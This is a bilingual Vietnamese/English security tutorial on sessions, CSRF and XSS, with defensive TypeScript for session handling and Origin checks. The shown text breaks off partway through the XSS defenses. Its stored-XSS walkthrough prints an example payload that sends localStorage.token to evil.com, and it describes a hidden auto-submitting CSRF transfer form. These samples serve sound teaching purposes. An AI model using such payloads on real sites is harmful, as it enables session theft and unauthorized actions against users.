---
title_vi: "Bảo mật end-to-end: session, CSRF, XSS, IDOR"
title_en: "End-to-end security: sessions, CSRF, XSS, IDOR"
summary_vi: "Lỗ hổng web nghiêm trọng thường nằm ở chỗ frontend và backend giả định về nhau. Bài này mổ xẻ cơ chế bên dưới: trình duyệt quyết định gửi cookie thế nào, phiên được tra cứu ra sao ở mỗi request, từng bước của tấn công CSRF, XSS, IDOR và vì sao mỗi lớp phòng thủ chặn được bước nào, kèm thiết kế phòng thủ nhiều lớp và cách đưa vào quy trình."
summary_en: "Serious web vulnerabilities usually sit where frontend and backend make assumptions about each other. This article takes apart the mechanisms underneath: how the browser decides to send a cookie, how a session is looked up on every request, each step of CSRF, XSS and IDOR attacks and exactly which step each defense breaks, plus layered defense design and how to build it into the process."
tags: security, session, csrf, xss, idor, cookies, csp, fullstack, senior, interview
---

:::vi
## 1. Vấn đề: bảo mật bị rơi giữa hai phía

Ở mức senior, câu hỏi không còn là "XSS là gì" mà là: **trong kiến trúc của chúng ta, lớp nào chịu trách nhiệm phòng thủ cái gì, và nếu một lớp hỏng thì chuyện gì xảy ra?** Bốn mối đe doạ trong bài này đều là lỗi ở đường nối giữa frontend và backend:

- **Session**: frontend lưu token ở đâu, backend cấp và thu hồi phiên thế nào. Quyết định này quyết định thiệt hại khi có XSS và việc có cần chống CSRF hay không.
- **CSRF**: trình duyệt tự đính cookie vào request xuất phát từ trang khác; backend phải phân biệt được request người dùng thật sự chủ động gửi.
- **XSS**: dữ liệu người dùng nhập đi từ database qua API tới giao diện; chỗ nào render nó như code là chỗ đó có lỗ hổng.
- **IDOR**: giao diện chỉ hiển thị đơn hàng của bạn, nhưng API có kiểm tra không, hay chỉ cần đổi ID trong URL?

Nguyên tắc nền tảng: **mọi thứ đến từ trình duyệt đều do kẻ tấn công kiểm soát được**, gồm body, query, header tuỳ chỉnh, ID, và cả code frontend (họ có thể gọi API bằng `curl`, bỏ qua giao diện). Thứ duy nhất server có thể tin là những gì nó tự lưu (phiên, quyền trong database) và một số header mà trình duyệt cấm JavaScript tự đặt (như `Origin`, `Sec-Fetch-Site`), nhưng chỉ khi request đi qua một trình duyệt trung thực.

Sơ đồ dưới đây là chuỗi kiểm tra mà một request thay đổi dữ liệu nên đi qua phía server. Mỗi bước chặn một lớp tấn công khác nhau, và phần còn lại của bài giải thích từng bước.

Chi tiết từng phía: [Bảo mật frontend: XSS, CSRF, CSP](#/frontend/middle/frontend-security), [Bảo mật backend: OWASP Top 10](#/backend/middle/backend-security), [Lỗ hổng web: SQLi, XSS, SSRF](#/security/junior/web-vulns). Bài này tập trung vào thiết kế xuyên suốt.
:::
:::en
## 1. The problem: security falls between the two sides

At senior level the question is no longer "what is XSS" but: **in our architecture, which layer defends against what, and what happens when one layer fails?** The four threats here are all failures at the seam between frontend and backend:

- **Sessions**: where the frontend keeps tokens, how the backend issues and revokes sessions. This decision determines the damage from XSS and whether you need CSRF protection.
- **CSRF**: the browser automatically attaches cookies to requests that originate on other sites; the backend must tell apart the requests the user actually meant to send.
- **XSS**: user input travels from the database through the API to the UI; wherever it's rendered as code, there's a hole.
- **IDOR**: the UI only shows your orders, but does the API check, or does changing an ID in the URL work?

The foundational rule: **everything that comes from the browser is attacker-controllable**: body, query, custom headers, IDs, and even the frontend code (they can call the API with `curl` and skip the UI entirely). The only things the server can trust are what it stores itself (sessions, permissions in the database) and certain headers browsers forbid JavaScript from setting (like `Origin` and `Sec-Fetch-Site`), and the latter only when the request comes through an honest browser.

The diagram below is the chain of checks a state-changing request should pass on the server. Each step stops a different class of attack, and the rest of the article explains each one.

Per-side details: [Frontend security: XSS, CSRF, CSP](#/frontend/middle/frontend-security), [Backend security: OWASP Top 10](#/backend/middle/backend-security), [Web vulnerabilities: SQLi, XSS, SSRF](#/security/junior/web-vulns). This article focuses on end-to-end design.
:::

```mermaid
flowchart LR
    B["Browser request with cookie"] --> S["1. Session lookup: who is this"]
    S -- "no valid session" --> R401["401"]
    S --> C["2. CSRF check: did the user mean it"]
    C -- "foreign Origin" --> R403["403"]
    C --> V["3. Schema validation: allowlisted fields only"]
    V -- "unknown fields" --> R400["400"]
    V --> A["4. Authorization: may this user touch this object"]
    A -- "not allowed" --> R404["404"]
    A --> Q["5. Query scoped by owner or tenant"]
    Q --> O["6. Response, encoded per output context"]
```

:::vi
## 2. Mô hình bảo mật của trình duyệt: origin, site và cách cookie được gửi

Không hiểu ba khái niệm này thì không thể lý giải CSRF hay SameSite.

**Origin** = scheme + host + port. `https://app.example.com` và `https://api.example.com` là **hai origin khác nhau**. **Same-Origin Policy (SOP)** quy định: JavaScript ở origin A có thể *gửi* request tới origin B (form, `<img>`, `fetch`), nhưng **không được đọc** response của B trừ khi B cho phép qua CORS. Ghi nhớ điểm này: SOP chặn *đọc*, không chặn *gửi*. CSRF tồn tại chính vì kẽ hở đó.

**Site** = scheme + "registrable domain" (eTLD+1, xác định theo Public Suffix List). `app.example.com` và `evil.example.com` có cùng registrable domain `example.com`, nên là **cùng site** dù khác origin. Còn `a.github.io` và `b.github.io` lại là khác site, vì `github.io` nằm trong Public Suffix List.

**Trình duyệt quyết định gửi cookie thế nào.** Mỗi khi chuẩn bị gửi một request, trình duyệt duyệt "cookie jar" và với từng cookie kiểm tra lần lượt:

1. **Domain**: host của request có khớp domain của cookie không? Cookie không có thuộc tính `Domain` chỉ gửi cho đúng host đã đặt nó (host-only). Có `Domain=example.com` thì gửi cho mọi subdomain.
2. **Path**: đường dẫn request có bắt đầu bằng `Path` của cookie không.
3. **Secure**: cookie có `Secure` chỉ gửi qua HTTPS.
4. **Hết hạn**: cookie quá `Expires`/`Max-Age` bị bỏ.
5. **SameSite**: so sánh site của **trang đang khởi tạo request** với site của URL đích. Nếu cùng site thì gửi. Nếu khác site (cross-site): `Strict` không gửi; `Lax` chỉ gửi khi là điều hướng cấp cao nhất (đổi URL trên thanh địa chỉ) với method an toàn như GET; `None` (bắt buộc kèm `Secure`) luôn gửi.

Điều quan trọng: **cookie được gắn theo đích, không theo người gửi**. Server không biết request đến từ trang của mình hay từ `evil.com`, nó chỉ thấy cookie hợp lệ. Bảng sau tóm tắt request từ `https://evil.com` tới `https://app.example.com`:
:::
:::en
## 2. The browser security model: origin, site, and how cookies get sent

Without these three concepts you can't reason about CSRF or SameSite.

**Origin** = scheme + host + port. `https://app.example.com` and `https://api.example.com` are **two different origins**. The **Same-Origin Policy (SOP)** says: JavaScript on origin A may *send* requests to origin B (forms, `<img>`, `fetch`) but **may not read** B's responses unless B allows it via CORS. Remember this: SOP blocks *reading*, not *sending*. CSRF exists precisely because of that gap.

**Site** = scheme + "registrable domain" (eTLD+1, determined by the Public Suffix List). `app.example.com` and `evil.example.com` share the registrable domain `example.com`, so they are **the same site** despite being different origins. Whereas `a.github.io` and `b.github.io` are different sites, because `github.io` is on the Public Suffix List.

**How the browser decides to send a cookie.** Every time it is about to send a request, the browser walks its cookie jar and checks each cookie in turn:

1. **Domain**: does the request host match the cookie's domain? A cookie without a `Domain` attribute only goes to the exact host that set it (host-only). With `Domain=example.com` it goes to every subdomain.
2. **Path**: does the request path start with the cookie's `Path`?
3. **Secure**: a `Secure` cookie only goes over HTTPS.
4. **Expiry**: cookies past `Expires`/`Max-Age` are dropped.
5. **SameSite**: compare the site of **the page initiating the request** with the site of the target URL. Same site: send. Cross-site: `Strict` doesn't send; `Lax` only sends on a top-level navigation (the address bar URL changes) with a safe method like GET; `None` (which requires `Secure`) always sends.

The key point: **cookies are attached based on the destination, not the sender**. The server can't tell whether a request came from its own page or from `evil.com`; it just sees a valid cookie. The table summarizes requests from `https://evil.com` to `https://app.example.com`:
:::

| Request từ evil.com / Request from evil.com | `SameSite=Strict` | `SameSite=Lax` | `SameSite=None; Secure` |
|---|---|---|---|
| `<a href>` click, top-level GET | ❌ | ✅ | ✅ |
| Auto-submitting `<form method=POST>` | ❌ | ❌ | ✅ |
| `<img src>` / `<iframe>` | ❌ | ❌ | ✅ |
| `fetch(..., { credentials: 'include' })` | ❌ | ❌ | ✅ (response unreadable without CORS) |
| Request from `evil.example.com` (same site) | ✅ | ✅ | ✅ |

:::vi
Dòng cuối là lý do SameSite không bao giờ là phòng thủ đầy đủ khi bạn có subdomain không hoàn toàn tin cậy. Thêm một chi tiết: Chrome áp dụng `Lax` làm mặc định cho cookie không khai báo `SameSite`, nhưng không phải trình duyệt nào cũng làm vậy, nên **luôn khai báo tường minh**.
:::
:::en
The last row is why SameSite is never a complete defense when you have subdomains that aren't fully trusted. One more detail: Chrome treats cookies without a `SameSite` attribute as `Lax` by default, but not every browser does, so **always set it explicitly**.
:::

:::vi
## 3. Session: cơ chế tra cứu, nơi lưu, vòng đời

**Hai mô hình chính:**

- **Session phía server + cookie**: server lưu phiên (Redis/database), trình duyệt chỉ giữ một session ID ngẫu nhiên. Ở mỗi request: (1) middleware đọc cookie `__Host-sid`; (2) tra key đó trong Redis; (3) không thấy hoặc đã hết hạn thì coi như chưa đăng nhập; (4) thấy thì gắn `req.user` và có thể gia hạn idle timeout. Thu hồi tức thì: xoá key là xong. Chi phí: một lần tra cứu mỗi request và một kho lưu chung cho nhiều instance.
- **Token tự chứa (JWT)**: server xác minh chữ ký và `exp` mà không tra cứu gì. Đổi lại **không thu hồi được** trước khi hết hạn, trừ khi thêm danh sách thu hồi hoặc "token version" trong database, tức là quay lại tra cứu phía server. Vì vậy thường dùng access token ngắn hạn kèm refresh token. Xem [JWT và OAuth 2.0](#/backend/junior/jwt-oauth).

Session ID phải được sinh bằng nguồn ngẫu nhiên an toàn về mật mã (ví dụ `crypto.randomBytes(32)`), đủ dài để không thể đoán. Session ID tăng dần hay dựa trên thời gian là lỗ hổng.

**Lưu ở đâu trên trình duyệt?**

- `localStorage`/biến JS: JavaScript đọc được, nên **một lỗi XSS là mất token**: script độc gửi token về server của kẻ tấn công, họ dùng nó từ máy khác cho tới khi hết hạn, kể cả khi nạn nhân đã đóng tab. Không cần chống CSRF vì trình duyệt không tự gửi.
- **Cookie `HttpOnly`**: JavaScript không đọc được, nên XSS không mang phiên đi được. XSS vẫn có thể gửi request **trong** phiên của nạn nhân khi trang đang mở, nhưng thiệt hại bị giới hạn về thời gian và có thể bị chặn bởi bước xác thực lại. Đổi lại phải chống CSRF.

Khuyến nghị phổ biến cho web app: **cookie `HttpOnly` + chống CSRF**, hoặc mẫu BFF giữ token ở server ([Backend for Frontend](#/fullstack/senior/bff)). XSS phổ biến và khó loại bỏ hoàn toàn (một thư viện bên thứ ba bị chiếm là đủ), còn CSRF có giải pháp chuẩn và rẻ. Vậy nên giới hạn thiệt hại của XSS là ưu tiên.

**Thuộc tính cookie phiên, và mỗi thuộc tính chặn gì:**

- `HttpOnly`: chặn `document.cookie` đọc được, tức là chặn XSS đánh cắp phiên.
- `Secure`: chặn gửi qua HTTP thường, tức là chặn nghe lén trên mạng.
- `SameSite=Lax` (hoặc `Strict`): chặn phần lớn request cross-site mang theo cookie.
- Tiền tố **`__Host-`**: trình duyệt chỉ chấp nhận cookie nếu có `Secure`, `Path=/` và **không có `Domain`**. Kết quả: cookie là host-only, và một subdomain khác (`evil.example.com`) không thể đặt một cookie trùng tên để ghi đè hoặc "cài" phiên cho bạn.
- Không đặt `Domain=.example.com` trừ khi thật sự cần chia sẻ giữa subdomain; mọi subdomain (kể cả trang marketing do bên thứ ba host) sẽ nhận được cookie.

**Session fixation, từng bước:**

1. Kẻ tấn công lấy một session ID hợp lệ chưa đăng nhập, ví dụ `sid=ATTACKER`.
2. Họ tìm cách cài nó vào trình duyệt nạn nhân, ví dụ qua một subdomain đặt cookie cho `Domain=example.com`, hoặc app cũ nhận session ID qua URL.
3. Nạn nhân đăng nhập. Nếu server chỉ ghi `userId` vào phiên hiện có, phiên `ATTACKER` giờ là phiên đã đăng nhập.
4. Kẻ tấn công dùng `sid=ATTACKER` và vào được tài khoản.

Phòng thủ: **tạo session ID mới khi đăng nhập** (và khi nâng quyền), huỷ phiên cũ. Bước 3 khi đó sinh ra ID mới mà kẻ tấn công không biết. Tiền tố `__Host-` chặn thêm bước 2.

**Vòng đời phiên:**

- Hết hạn khi không hoạt động (idle timeout) và hết hạn tuyệt đối, để token bị lộ không dùng được mãi.
- Đăng xuất phải huỷ phiên **ở server**, không chỉ xoá cookie: cookie đã bị sao chép thì xoá phía trình duyệt không có tác dụng.
- Đổi mật khẩu hoặc phát hiện bất thường: thu hồi mọi phiên của người dùng (cần index `userId → sessions`).
- Refresh token nên được **xoay vòng** (mỗi lần dùng cấp cái mới, cái cũ vô hiệu) và phát hiện tái sử dụng: nếu một refresh token đã dùng rồi lại xuất hiện, nghĩa là có hai bên đang giữ nó, nên thu hồi cả chuỗi. Xem [Đăng nhập end-to-end](#/fullstack/junior/auth-end-to-end).
:::
:::en
## 3. Sessions: lookup mechanics, storage, lifecycle

**Two main models:**

- **Server-side sessions + cookie**: the server stores the session (Redis/database), the browser only holds a random session ID. On each request: (1) middleware reads the `__Host-sid` cookie; (2) looks the key up in Redis; (3) if missing or expired, the user is treated as logged out; (4) if found, it sets `req.user` and may extend the idle timeout. Revocation is instant: delete the key. Cost: one lookup per request and shared storage across instances.
- **Self-contained tokens (JWT)**: the server verifies the signature and `exp` without any lookup. In exchange they **can't be revoked** before expiry unless you add a revocation list or a "token version" in the database, i.e. back to a server-side lookup. Hence short-lived access tokens plus refresh tokens. See [JWT and OAuth 2.0](#/backend/junior/jwt-oauth).

Session IDs must come from a cryptographically secure random source (e.g. `crypto.randomBytes(32)`) and be long enough to be unguessable. Incrementing or time-based session IDs are a vulnerability.

**Where in the browser?**

- `localStorage`/a JS variable: readable by JavaScript, so **one XSS bug loses the token**: the malicious script ships it to the attacker's server, and they use it from another machine until it expires, even after the victim closes the tab. No CSRF protection needed because the browser doesn't send it automatically.
- **An `HttpOnly` cookie**: unreadable by JavaScript, so XSS can't take the session away. XSS can still send requests **within** the victim's session while the page is open, but the damage is time-bounded and can be blocked by re-authentication steps. In exchange you need CSRF protection.

The common recommendation for web apps: **an `HttpOnly` cookie + CSRF protection**, or the BFF pattern keeping tokens on the server ([Backend for Frontend](#/fullstack/senior/bff)). XSS is common and hard to eliminate completely (one compromised third-party library is enough), while CSRF has standard, cheap fixes. So limiting XSS's blast radius is the priority.

**Session cookie attributes, and what each one stops:**

- `HttpOnly`: blocks `document.cookie` from reading it, i.e. stops XSS from stealing the session.
- `Secure`: blocks sending over plain HTTP, i.e. stops network eavesdropping.
- `SameSite=Lax` (or `Strict`): blocks most cross-site requests from carrying the cookie.
- The **`__Host-`** prefix: browsers only accept the cookie with `Secure`, `Path=/` and **no `Domain`**. Result: the cookie is host-only, and another subdomain (`evil.example.com`) can't set a same-named cookie to overwrite or "plant" a session on you.
- Don't set `Domain=.example.com` unless you truly need cross-subdomain sharing; every subdomain (including a third-party-hosted marketing site) will receive the cookie.

**Session fixation, step by step:**

1. The attacker obtains a valid, not-logged-in session ID, say `sid=ATTACKER`.
2. They get it planted in the victim's browser, e.g. via a subdomain setting a cookie for `Domain=example.com`, or a legacy app that accepts session IDs in the URL.
3. The victim logs in. If the server merely writes `userId` into the existing session, session `ATTACKER` is now authenticated.
4. The attacker uses `sid=ATTACKER` and is in the account.

Defense: **issue a new session ID at login** (and on privilege elevation) and destroy the old one. Step 3 then produces a new ID the attacker doesn't know. The `__Host-` prefix additionally blocks step 2.

**Session lifecycle:**

- Idle timeout plus an absolute expiry, so a leaked token isn't usable forever.
- Logout must destroy the session **on the server**, not just clear the cookie: if the cookie was copied, clearing it in the browser does nothing.
- Password change or detected anomaly: revoke all of the user's sessions (needs a `userId → sessions` index).
- Refresh tokens should be **rotated** (each use issues a new one and invalidates the old) with reuse detection: if an already-used refresh token shows up again, two parties hold it, so revoke the whole chain. See [End-to-end login](#/fullstack/junior/auth-end-to-end).
:::

```ts
// server: login with session regeneration and hardened cookie
app.post('/api/login', loginRateLimit, async (req, res) => {
  const { email, password } = LoginInput.parse(req.body)
  const user = await auth.verifyPassword(email, password)
  if (!user) return res.status(401).json({ error: 'INVALID_CREDENTIALS' }) // same message for unknown email

  await sessions.destroy(req.cookies['__Host-sid']) // drop any pre-login session (fixation)
  const sid = crypto.randomBytes(32).toString('base64url') // unguessable
  await sessions.create(sid, { userId: user.id, createdAt: Date.now() }, { ttlSeconds: 60 * 60 * 24 * 7 })

  res.cookie('__Host-sid', sid, {
    httpOnly: true,
    secure: true,
    sameSite: 'lax',
    path: '/', // required by the __Host- prefix; no `domain` attribute
    maxAge: 1000 * 60 * 60 * 24 * 7,
  })
  res.json({ id: user.id, name: user.name })
})

// every request: resolve the session from the server-side store
export async function loadSession(req: Request, _res: Response, next: NextFunction) {
  const sid = req.cookies['__Host-sid']
  const session = sid ? await sessions.get(sid) : null // missing or expired -> anonymous
  req.user = session ? await users.findById(session.userId) : undefined
  next()
}
```

:::vi
## 4. CSRF: tấn công từng bước và vì sao mỗi phòng thủ chặn được

**CSRF** (Cross-Site Request Forgery) lợi dụng đúng hai sự thật ở mục 2: trình duyệt cho phép trang khác *gửi* request, và cookie được gắn theo đích. Kịch bản với app chuyển tiền có cookie `SameSite=None` (hoặc trình duyệt không áp dụng SameSite):

1. Nạn nhân đã đăng nhập `bank.example`, cookie phiên nằm trong trình duyệt.
2. Nạn nhân mở `evil.com` (link trong email, quảng cáo).
3. Trang `evil.com` chứa một `<form method="POST" action="https://bank.example/api/transfer">` với các trường ẩn `to=attacker&amount=1000`, và một dòng script tự `submit()`.
4. Trình duyệt gửi POST tới `bank.example`. Theo quy tắc ở mục 2, cookie phiên được gắn vào.
5. Server thấy phiên hợp lệ, body hợp lệ, và thực hiện chuyển tiền.
6. Kẻ tấn công không đọc được response (SOP chặn), nhưng họ không cần đọc: thiệt hại đã xảy ra ở bước 5.

Lưu ý form HTML chỉ gửi được `application/x-www-form-urlencoded`, `multipart/form-data` hoặc `text/plain`. Nếu server chấp nhận cả các kiểu này cho endpoint vốn nhận JSON, kẻ tấn công vẫn khai thác được.

**Mỗi lớp phòng thủ phá bước nào:**

- **`SameSite=Lax/Strict`** phá **bước 4**: trình duyệt không gắn cookie vào POST cross-site, server nhận request không có phiên và trả 401. Giới hạn: không bảo vệ khi request đến từ cùng site (subdomain bị chiếm), không bảo vệ endpoint GET thay đổi trạng thái (Lax vẫn gửi cookie cho điều hướng GET), và một số cookie bắt buộc `SameSite=None` (nhúng cross-site, một số luồng SSO).
- **Kiểm tra header `Origin`** phá **bước 5**: ở bước 4, trình duyệt tự đặt `Origin: https://evil.com`. Đây là header "cấm" (forbidden header): script trên trang không thể sửa nó. Server so với danh sách origin cho phép và trả 403. Khi thiếu `Origin` (một số trường hợp cũ), dùng `Referer` làm dự phòng; khi thiếu cả hai với request thay đổi trạng thái, an toàn nhất là từ chối. Header `Sec-Fetch-Site` (Fetch Metadata) ở trình duyệt hiện đại cho biết thẳng `same-origin`, `same-site` hay `cross-site`, cũng dùng được theo cùng cách.
- **CSRF token** phá **bước 3**: server sinh một token ngẫu nhiên gắn với phiên, nhúng vào trang hoặc trả qua API, và đòi request thay đổi trạng thái gửi kèm token (trường ẩn hoặc header). Trang `evil.com` không thể biết token vì muốn biết thì phải *đọc* trang của bạn, mà SOP cấm đọc. Biến thể "double-submit cookie" so token trong cookie với token trong header; nên ký token bằng HMAC gắn với session ID, vì nếu không, một subdomain có thể ghi đè cookie token.
- **Bắt buộc `Content-Type: application/json` hoặc header tuỳ chỉnh** phá **bước 3**: form HTML không gửi được JSON hay header tuỳ chỉnh. Muốn gửi bằng `fetch`, trình duyệt phải chạy **CORS preflight** (`OPTIONS`) trước, và nếu server không trả `Access-Control-Allow-Origin` cho `evil.com` kèm credentials thì request thật không bao giờ được gửi. Lớp này chỉ an toàn khi server **từ chối** mọi Content-Type khác và CORS không phản chiếu origin tuỳ ý. Xem [CORS](#/fullstack/fresher/cors).

Quy tắc kèm theo: **GET không bao giờ thay đổi trạng thái**. Nó vừa đóng lỗ hổng của Lax, vừa tránh các request thay đổi dữ liệu do trình duyệt prefetch hoặc crawler gửi.

Sơ đồ dưới đây vẽ lại kịch bản trên, với điểm mà từng lớp phòng thủ cắt đứt chuỗi.
:::
:::en
## 4. CSRF: the attack step by step and why each defense stops it

**CSRF** (Cross-Site Request Forgery) exploits exactly the two facts from section 2: browsers let other pages *send* requests, and cookies are attached by destination. Scenario with a money-transfer app whose cookie is `SameSite=None` (or a browser that doesn't apply SameSite):

1. The victim is logged in to `bank.example`; the session cookie is in the browser.
2. The victim opens `evil.com` (a link in an email, an ad).
3. `evil.com` contains a `<form method="POST" action="https://bank.example/api/transfer">` with hidden fields `to=attacker&amount=1000`, plus one line of script calling `submit()`.
4. The browser sends the POST to `bank.example`. By the rules in section 2, the session cookie is attached.
5. The server sees a valid session, a valid body, and performs the transfer.
6. The attacker can't read the response (SOP blocks it), but doesn't need to: the damage happened in step 5.

Note that HTML forms can only send `application/x-www-form-urlencoded`, `multipart/form-data` or `text/plain`. If the server also accepts these types on an endpoint meant for JSON, the attacker can still exploit it.

**Which step each defense breaks:**

- **`SameSite=Lax/Strict`** breaks **step 4**: the browser doesn't attach the cookie to a cross-site POST, so the server sees no session and returns 401. Limits: no protection when the request comes from the same site (a compromised subdomain), none for state-changing GET endpoints (Lax still sends cookies on GET navigations), and some cookies must be `SameSite=None` (cross-site embeds, some SSO flows).
- **Checking the `Origin` header** breaks **step 5**: in step 4 the browser itself sets `Origin: https://evil.com`. It's a forbidden header: script on the page can't change it. The server compares it to its allowed origins and returns 403. When `Origin` is missing (some legacy cases), fall back to `Referer`; when both are missing on a state-changing request, rejecting is safest. The `Sec-Fetch-Site` header (Fetch Metadata) in modern browsers states directly `same-origin`, `same-site` or `cross-site` and can be used the same way.
- **A CSRF token** breaks **step 3**: the server generates a random token bound to the session, embeds it in the page or returns it via the API, and requires state-changing requests to send it back (a hidden field or header). `evil.com` can't know the token because it would have to *read* your page, which SOP forbids. The "double-submit cookie" variant compares a token in a cookie with one in a header; sign it with an HMAC bound to the session ID, because otherwise a subdomain could overwrite the token cookie.
- **Requiring `Content-Type: application/json` or a custom header** breaks **step 3**: HTML forms can't send JSON or custom headers. To send them with `fetch`, the browser must first run a **CORS preflight** (`OPTIONS`), and unless the server answers with `Access-Control-Allow-Origin` for `evil.com` plus credentials, the real request is never sent. This layer is only safe if the server **rejects** every other Content-Type and CORS doesn't reflect arbitrary origins. See [CORS](#/fullstack/fresher/cors).

The accompanying rule: **GET never changes state**. It closes Lax's gap and also avoids data changes triggered by browser prefetching or crawlers.

The diagram below redraws the scenario with the point where each defense cuts the chain.
:::

```mermaid
sequenceDiagram
    participant V as Victim browser
    participant E as evil.com
    participant A as app server
    V->>E: open attacker page
    E-->>V: page with hidden auto-submit form
    Note over V: token defense - attacker cannot read the CSRF token, so the form lacks it
    V->>A: POST /api/transfer with Origin evil.com
    Note over V,A: SameSite defense - browser omits the session cookie on this cross-site POST
    A->>A: session lookup, then Origin check
    Note over A: Origin defense - evil.com not in allowlist, reject with 403
    A-->>V: 401 or 403, no transfer
```

```ts
// server: Origin / Fetch Metadata check for all state-changing requests (on top of SameSite)
const ALLOWED_ORIGINS = new Set([process.env.APP_ORIGIN!]) // e.g. https://app.example.com

export function csrfOriginCheck(req: Request, res: Response, next: NextFunction) {
  if (['GET', 'HEAD', 'OPTIONS'].includes(req.method)) return next() // safe methods must not mutate
  if (req.get('Sec-Fetch-Site') === 'cross-site') return res.status(403).json({ error: 'CSRF_CROSS_SITE' })
  const origin = req.get('Origin') ?? originFromReferer(req.get('Referer'))
  if (!origin || !ALLOWED_ORIGINS.has(origin)) {
    return res.status(403).json({ error: 'CSRF_ORIGIN_MISMATCH' })
  }
  if (!req.is('application/json')) return res.status(415).end() // forms cannot send JSON
  next()
}

function originFromReferer(ref?: string) {
  try { return ref ? new URL(ref).origin : undefined } catch { return undefined }
}
```

:::vi
## 5. XSS: dữ liệu biến thành code như thế nào

**XSS** xảy ra khi dữ liệu không tin cậy được trình duyệt phân tích như HTML hoặc JavaScript. Vì code đó chạy **trong origin của bạn**, SOP không bảo vệ gì nữa: nó đọc được DOM, gọi được API với cookie của người dùng, đọc được `localStorage`. Ba dạng:

- **Stored**: payload được lưu (bình luận, tên hiển thị) và chạy với mọi người xem.
- **Reflected**: payload nằm trong request (query string) và được server chèn thẳng vào response.
- **DOM-based**: code frontend tự lấy dữ liệu (như `location.hash`) đưa vào sink nguy hiểm như `innerHTML`, không qua server.

**Stored XSS từng bước:**

1. Kẻ tấn công đặt tên hiển thị là `<img src=x onerror="fetch('https://evil.com/?c='+localStorage.token)">`.
2. API lưu nguyên chuỗi vào database. Lưu thô là đúng, chưa có lỗi ở đây.
3. Nạn nhân mở trang danh sách thành viên. Một component render tên bằng `innerHTML` hoặc `dangerouslySetInnerHTML`.
4. HTML parser của trình duyệt thấy thẻ `<img>`, tạo phần tử, tải `src=x`, lỗi, và chạy thuộc tính `onerror` như JavaScript.
5. Script gửi token về `evil.com`. Nếu token nằm trong cookie `HttpOnly`, bước này thất bại, nhưng script vẫn có thể gọi `fetch('/api/...')` thay nạn nhân.

Lỗi nằm ở **bước 3**: dữ liệu bị đưa vào một **ngữ cảnh mà parser coi là code**. Escaping hoạt động vì nó đổi các ký tự có nghĩa với parser (`<` thành `&lt;`, `"` thành `&quot;`) để parser coi chúng là văn bản. Nhưng mỗi ngữ cảnh có quy tắc riêng: escape HTML không bảo vệ khi giá trị nằm trong thuộc tính `href` (`javascript:` không chứa ký tự nào cần escape), trong một chuỗi JS, hay trong CSS. Đó là lý do nguyên tắc là **encode theo ngữ cảnh khi xuất ra**.

**React escape mặc định** khi render `{value}` (nó gán `textContent`, không parse HTML), nên XSS trong ứng dụng React thường đến từ các **lối thoát**:

- `dangerouslySetInnerHTML` với nội dung chưa làm sạch (rich text, markdown render ra HTML, nội dung CMS).
- URL người dùng nhập trong `href`/`src`: `javascript:alert(1)`. Phải kiểm tra scheme (`http:`, `https:`, `mailto:`) trước khi render.
- Nhúng dữ liệu vào `<script>` khi SSR (`window.__STATE__ = ${JSON.stringify(data)}`): HTML parser tìm `</script>` trước khi JS engine thấy chuỗi, nên `</script>` trong dữ liệu đóng thẻ sớm. Phải escape `<` khi serialize hoặc dùng cơ chế của framework.
- Thao tác DOM trực tiếp (`innerHTML`, `insertAdjacentHTML`), thư viện bên thứ ba, `eval`, `new Function`.

**Phòng thủ xuyên suốt:**

- **Backend lưu dữ liệu thô, encode theo ngữ cảnh lúc xuất ra**. Đừng "escape khi lưu": dữ liệu bị escape hai lần khi hiển thị, và các client khác (mobile, email, export CSV) cần dạng thô với cách encode riêng.
- **HTML do người dùng cung cấp** phải được làm sạch bằng thư viện chuyên dụng (như DOMPurify) với danh sách cho phép. Sanitizer parse HTML thành cây DOM, bỏ mọi thẻ và thuộc tính ngoài danh sách (`<script>`, `on*`, `href` có scheme nguy hiểm), rồi serialize lại. Dùng danh sách cho phép thay vì danh sách cấm vì trình duyệt có quá nhiều cách thực thi code để liệt kê hết.
- **Content Security Policy (CSP)** là lớp giảm thiểu khi các lớp trên hỏng (xem mục 6).
- **Giảm thiệt hại**: cookie `HttpOnly`, không giữ token trong JS, yêu cầu xác thực lại cho thao tác nhạy cảm (đổi email, mật khẩu, thanh toán). Script XSS không biết mật khẩu, nên bước xác thực lại chặn được nó.
:::
:::en
## 5. XSS: how data becomes code

**XSS** happens when untrusted data gets parsed by the browser as HTML or JavaScript. Because that code runs **in your origin**, SOP no longer protects anything: it can read the DOM, call APIs with the user's cookies, read `localStorage`. Three forms:

- **Stored**: the payload is saved (a comment, a display name) and runs for everyone who views it.
- **Reflected**: the payload is in the request (query string) and the server inserts it directly into the response.
- **DOM-based**: frontend code itself takes data (like `location.hash`) and feeds it into a dangerous sink such as `innerHTML`, without the server involved.

**Stored XSS step by step:**

1. The attacker sets their display name to `<img src=x onerror="fetch('https://evil.com/?c='+localStorage.token)">`.
2. The API stores the raw string in the database. Storing raw is correct; no bug yet.
3. The victim opens the members page. A component renders the name via `innerHTML` or `dangerouslySetInnerHTML`.
4. The browser's HTML parser sees an `<img>` tag, creates the element, loads `src=x`, fails, and runs the `onerror` attribute as JavaScript.
5. The script sends the token to `evil.com`. If the token lives in an `HttpOnly` cookie, this step fails, but the script can still call `fetch('/api/...')` as the victim.

The bug is in **step 3**: data was placed into a **context the parser treats as code**. Escaping works because it turns characters meaningful to the parser (`<` into `&lt;`, `"` into `&quot;`) so the parser treats them as text. But each context has its own rules: HTML escaping doesn't help when the value sits in an `href` attribute (`javascript:` contains nothing to escape), inside a JS string, or in CSS. That's why the rule is **encode per context on output**.

**React escapes by default** when rendering `{value}` (it sets `textContent` and never parses HTML), so XSS in React apps usually comes through the **escape hatches**:

- `dangerouslySetInnerHTML` with unsanitized content (rich text, markdown rendered to HTML, CMS content).
- User-supplied URLs in `href`/`src`: `javascript:alert(1)`. Check the scheme (`http:`, `https:`, `mailto:`) before rendering.
- Embedding data in a `<script>` during SSR (`window.__STATE__ = ${JSON.stringify(data)}`): the HTML parser looks for `</script>` before the JS engine ever sees the string, so a `</script>` in the data closes the tag early. Escape `<` when serializing or use the framework's mechanism.
- Direct DOM manipulation (`innerHTML`, `insertAdjacentHTML`), third-party libraries, `eval`, `new Function`.

**End-to-end defenses:**

- **The backend stores raw data and encodes per context on output**. Don't "escape on save": data gets double-escaped on display, and other clients (mobile, email, CSV export) need the raw form with their own encoding.
- **User-supplied HTML** must be sanitized with a dedicated library (like DOMPurify) using an allowlist. The sanitizer parses the HTML into a DOM tree, drops every tag and attribute not on the list (`<script>`, `on*`, `href` with a dangerous scheme), then serializes it back. Use an allowlist rather than a denylist because browsers have too many ways to execute code to enumerate them all.
